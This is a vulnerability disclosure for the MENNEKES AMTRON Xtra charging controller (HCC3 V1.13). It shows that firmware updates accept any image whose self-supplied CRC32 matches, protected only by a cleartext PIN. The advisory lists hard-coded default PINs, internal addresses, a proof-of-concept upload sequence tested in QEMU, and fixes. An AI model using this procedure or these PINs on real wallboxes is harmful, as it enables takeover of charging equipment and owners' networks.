# MENNEKES AMTRON Xtra (HCC3 V1.13) — Firmware update has no signature verification: the device accepts any image whose own CRC32 matches, gated only by a PIN sent in clear text

| Field | Value |
|---|---|
| CVE ID | Pending (reserved) |
| CWE | CWE-347 (Improper Verification of Cryptographic Signature); also CWE-345 (Insufficient Verification of Data Authenticity), CWE-798 (Use of Hard-coded Credentials), CWE-319 (Cleartext Transmission of Sensitive Information) |
| CVSS 3.1 | 8.8 `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` (the device PIN is required; 9.8 with `PR:N` for units that still accept a built-in default PIN) |
| Affected firmware | `AMTRON_HCC3_1_13_10141.bin` (AMTRON Xtra charging controller "HCC3 V1.13"; single bare-metal Cortex-M4 image, Keil TcpNet web server, lwIP 1.3.1) |
| SHA-256 | `ba288eea64ee82f1abde82e30a320c437cef2bf7726eb9ce6783b9b1887e7f2c` (1,577,472 bytes) |
| Vendor | MENNEKES |
| Firmware ID | B06-13 |
| Report date | 2026-12-29 |

## CVE Submission Summary
The AMTRON Xtra charging controller's firmware update mechanism performs no cryptographic signature verification, checking only a CRC32 supplied inside the uploaded image itself. Combined with built-in default PINs and cleartext PIN transmission over HTTP, this allows an attacker with network access to upload and activate a tampered firmware image, as confirmed dynamically under full-system QEMU.
- **Affected Product & Firmware:** MENNEKES AMTRON Xtra charging controller (HCC3 V1.13), firmware `AMTRON_HCC3_1_13_10141.bin` (SHA-256 `ba288eea64ee82f1abde82e30a320c437cef2bf7726eb9ce6783b9b1887e7f2c`).
- **Vulnerability Type & CWE:** CWE-347 (Improper Verification of Cryptographic Signature); also CWE-345, CWE-798 (hard-coded default PINs), and CWE-319 (cleartext PIN in URL over HTTP). CVSS 3.1: 8.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`).
- **Vulnerable Component / Function:** MHCP JSON API on TCP 25000 — `ValidateSWUpdate` (`0x08045EC0` / worker `0x08021B0C`) and `FinishSWUpdate` (`0x08045F38` / `0x0801CBB2`).
- **Attack Vector & Preconditions:** Network access to the device's HTTP/MHCP service (LAN, WLAN, or device AP) and a valid PIN (default PINs `12345678`, `999999`, or `1111` on unprovisioned units, or a PIN sniffed in cleartext); attacker recomputes the image's CRC32 after modification.
- **Confirmed Impact:** Tampered image returns `SWStatus OK`, sets the activation flag, and triggers a software reset, enabling arbitrary firmware installation and full compromise of charging and network functions.

## Summary
The "Firmware Update" function of the AMTRON Xtra wallbox is a JSON/HTTP API ("MHCP", TCP 25000) in
which a client initialises a staging bank in the external NOR flash (`InitSWUpdate`), uploads a `.bin`
file in 512-byte base64 blocks (`SendSWBlock`) and asks the device to validate and finish it. The
validation consists solely of a CRC32 over the uploaded bytes compared with the CRC32 value that the
uploaded file carries in its own first word; the CRC range is also taken from the uploaded header.
No signature, MAC, vendor key, certificate or version binding exists anywhere in the update path, so
an attacker can modify the vendor image arbitrarily, recompute the CRC32 and the device reports
`SWStatus OK`, sets the activation flag and restarts. The only access control is a numeric PIN passed
as a clear-text URL parameter on every request; the firmware additionally contains hard-coded default
PIN values (`12345678`, `999999`, `1111`), which the emulated device accepts when no individual PIN
has been provisioned. This was confirmed dynamically: an unmodified vendor image running in
full-system QEMU accepted a tampered image (one byte of the embedded web page changed, CRC32 recomputed).

## Vulnerability Details
**Image format.** The file is the raw application image linked at `0x08010000` (the first 64 KiB boot
area of the internal flash is not part of it). Its 20-byte header is `[CRC32, entry, entry2, S, E]`:
word 0 is `0xC83BB237`, which equals `crc32(file[4 : 4+(E-S)])` with `S=0x08010004`, `E=0x081910E4`
(recomputed, matches). There is no version field, no signature block and no key material.

**Client side (embedded web page, `GET /`).** The page's JavaScript defines the API
(`url:"/MHCP/1.0/InitSWUpdate"` @ file `0x796DD`, `SendSWBlock` @ `0x7975D`, `ValidateSWUpdate` @
`0x798F0`, `FinishSWUpdate` @ `0x79864`) and the sequence `getInitSwUpdate` (`0x7BB84`) →
`sendUpdateChunked` (`0x7BBFC`) → `postUpdateChunk` (`0x7AEC5`: query `Pin`, body `{"Block": btoa(chunk)}`) →
`getValidateSwUpdate` (`0x7BFFD`, requires `SWStatus == "OK"`) → `getFinishSwUpdate` (`0x7C07D`).
The PIN is appended to every URL (`?Pin=<pin>&Date=...`) over plain HTTP (`defaultAmtronAddress:
"http://192.168.0.100:25000"` @ `0x7A13F`); the image contains no `https://` string and the emulated
device opens only ports 1900, 10080 and 25000 (`emulation_evidence/slots.tsv`).

**Server side (addresses are VAs, file offset = VA − 0x08010000).** Every `/MHCP/` request reaches the
entry point at `0x08044D0A` (GET dispatcher `0x08044A5C`, POST dispatcher `0x080448D6`, `SWStatus` strings
`0x08045324`/`0x08045334`/`0x08045344`); `InitSWUpdate` → handler `0x08045E36` → worker `0x0802190C` (selects the
staging bank `0x60000000`/`0x60200000`, erases 16 × 128 KiB sectors). `SendSWBlock` → handler
`0x08048FBA` (base64 decode `0x0804A822`, body `{"Block":...}`) → `0x0801CB66` → worker `0x080219CA`,
which appends the bytes to the NOR staging area through the AMD/Fujitsu write-buffer routine
`0x0801DC94`. `ValidateSWUpdate` → handler `0x08045EC0` → `0x08021B0C`, and this is the whole check:

- `0x08021A1E`: reads `E` and `S` back **from the staged (client-supplied) image** (offsets `0x10`/`0x0C`),
  requires `1000 < E-S < bank size`, computes `~crc32(staged[4 .. 4+(E-S)])` with `0x0801538C`;
- `0x08021AFC` returns the staged word 0 (the CRC value uploaded by the client); `0x08021B4E` compares
  both and writes an 8-byte marker at the end of the staging bank (`0x601EFFF8`) when they are equal;
- `FinishSWUpdate` → handler `0x08045F38` → `0x0801CBB2` repeats the same CRC compare, logs
  `"Successfully verified firmware image. Set flag and restart."` (string `0x08046140`), sets the
  activation flag (`0x802B588(8,4)`) and resets the controller.

![image](image/1.png)

![image](image/2.png)

The only other content check is a search for the marker string `##SW_FLAG_SUPPORTS_WGM110_V2##`
(literal `0x08069D24`) inside the staged image (`0x08021A80`, reached via the verify wrapper
`0x08021B68`); like the CRC it is satisfied by any image derived from the vendor file. The image does
contain crypto code — OpenSSL/PEM and wpa_supplicant-style strings such as `EAPOL`, `wps_handle_wsc_m5`,
`BEGIN CERTIFICATE-----`, `BEGIN RSA PRIVATE KEY-----` (file `0x128000`–`0x130000`, the WLAN module
library) — but the update call graph does not call any of it, and the image format has no
signature or certificate field.

**Access control.** The `Pin` query parameter is compared at `0x0804480C` with three configured strings;
a mismatch makes every MHCP handler answer `HTTP/1.1 403 Forbidden`. The defaults of these settings are
compiled into the firmware (`0x0802E65C`–`0x0802E710`: `1111`, `222222`, `33333333`, `000000000000`,
`999999`, `12345678`). In the emulated device, with empty configuration storage, `12345678`, `999999`
and `1111` were all accepted. The web form allows 0–8 digits (`pattern="[0-9]{0,8}"`, file `0x65031`).
![image](image/3.png)

## Proof of Concept
`poc/mhcp_update_poc.py` reproduces the vendor sequence against a lab target. It changes one byte of
the embedded page (`<title>MENNEKES AMTRON</title>` → `<title>MENXEKES AMTRON</title>`, file offset
`0x5E441`), stores `crc32(file[4:4+E-S])` into word 0 and uploads the result:

```sh
python3 poc/mhcp_update_poc.py --host 127.0.0.1 --port <port> --pin 12345678 \
    --firmware AMTRON_HCC3_1_13_10141.bin            # add --keep-crc for the negative control
GET  /MHCP/1.1/QSInfo?Pin=1234            -> HTTP/1.1 403 Forbidden
GET  /MHCP/1.1/QSInfo?Pin=12345678        -> HTTP/1.1 200 OK
GET  /MHCP/1.0/InitSWUpdate?Pin=...       -> {"SWStatus":"OK"}            (erases the staging bank)
POST /MHCP/1.0/SendSWBlock?Pin=...  x3081 -> HTTP/1.1 200 OK              (body {"Block":"<base64 512 B>"})
GET  /MHCP/1.0/ValidateSWUpdate?Pin=...   -> {"SWStatus":"OK"}            (tampered image)
GET  /MHCP/1.0/FinishSWUpdate?Pin=...     -> {"SWStatus":"OK"}            -> flag set, software reset
```
SHA-256 of the vendor image `ba288eea…7f2c`, of the tampered upload `acee4621…7e6a` (header word 0
`c83bb237` → `d418d0cc`). Raw request/response bytes: `emulation_evidence_glm/poc6_full/poc/`.

## Impact
An attacker who can reach the wallbox's web interface (same LAN/WLAN, or the device's own AP mode) and
knows or captures the PIN — it is transmitted in clear text in every request and defaults to one of
three hard-coded values on unprovisioned units — can install arbitrary firmware on the charging
controller: full control of the device and its persistence, including charging-current control, load
management, RFID/whitelist and energy metering, and a foothold on the customer network.

## Suggested Remediation
1. Sign firmware images (e.g. ECDSA/RSA-2048 over a hash of the header and payload) with a vendor key
   that is not in the public image, verify the signature in the application **and** in the bootloader
   before any flag is set, and store the public key in the bootloader-protected area.
2. Bind the image to the product/hardware and add an anti-rollback counter checked by the bootloader.
3. Replace the PIN-in-URL scheme by HTTPS with session tokens and per-device PINs that cannot be
   omitted; remove the compiled-in default PIN values from production firmware.

## Emulation Verification
**Level: full-system QEMU** (`qemu-system-arm` 10.2.1, `-M netduinoplus2 -cpu cortex-m4 -accel tcg`). The
vendor image runs unmodified on a board model (`poc/emu/board2.c`, building on `emulation_evidence/board.c`)
that provides RCC/RTC/DMA/Ethernet/ADC, an AMD command-set model of the external NOR window at
`0x60000000`, and a preset WGM110 module-state byte `0x200005A4 = 0x14` so `SendSWBlock` proceeds past
its state wait at `0x08039A48`. Execution starts from the reset vector in the embedded vector table
(`0x08190C00`). The complete command line is in `emulation_evidence_glm/poc6_full/command.txt`; scripts
are in `poc/emu/` (`repro.sh` → `carve.py`, `board2.c`, `emu_run.py`, `poc/poc_full.py`). The documented
path was re-run from an empty scratch directory with the same result (`emulation_evidence_glm/repro/`).

```sh
cd <report_dir> && export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
bash poc/emu/repro.sh /path/to/AMTRON_HCC3_1_13_10141.bin poc6 1 1     # tamper, fix CRC, finish
bash poc/emu/repro.sh /path/to/AMTRON_HCC3_1_13_10141.bin poc7 0 0     # negative control (stale CRC)
```

Observed (run `poc6`, QEMU pid 78244; `emulation_evidence_glm/poc6_full/`):
`GET /` → `HTTP/1.1 200 OK` (MENNEKES AMTRON page, 152,501 bytes); wrong or missing `Pin` → `403`;
`1111`, `999999`, `12345678` → `200 OK` with the `QSInfo` JSON (`"HCSW":"1.13"`); `InitSWUpdate` →
`OK` while the console printed `Erasing Flash sector 60000000 … 601E0000`; all 3081 `SendSWBlock`
requests → `200 OK` (19.3 s); `ValidateSWUpdate` → `{"SWStatus":"OK"}`; a QMP `pmemsave` of
`0x60000000` is byte-identical to the tampered image; `FinishSWUpdate` → `{"SWStatus":"OK"}` and the
console shows `Successfully verified firmware image. Set flag and restart.` … `PERFORMING SOFTWARE RESET!`
The standalone client gave the same result in a second boot (`emulation_evidence_glm/poc8_client/`).

![image](image/4_emulation.png)

Negative control (run `poc7`, fresh boot): the same tampered image with the original CRC word left in
place is uploaded completely (3081 × `200 OK`) but `ValidateSWUpdate` answers `{"SWStatus":"Not validated"}`
— i.e. the CRC32 is enforced and it is the *only* authenticity decision the device makes.

![image](image/5_emulation.png)

## References
- Firmware URL: https://www.mennekes.org/fileadmin/MEN-Deutschland/emobility/04_software/05_amtron_xtra/AMTRON_HCC3_1_13_10141.bin
- Firmware ID: B06-13
- Emulation evidence: `emulation_evidence/` and `emulation_evidence_glm/`
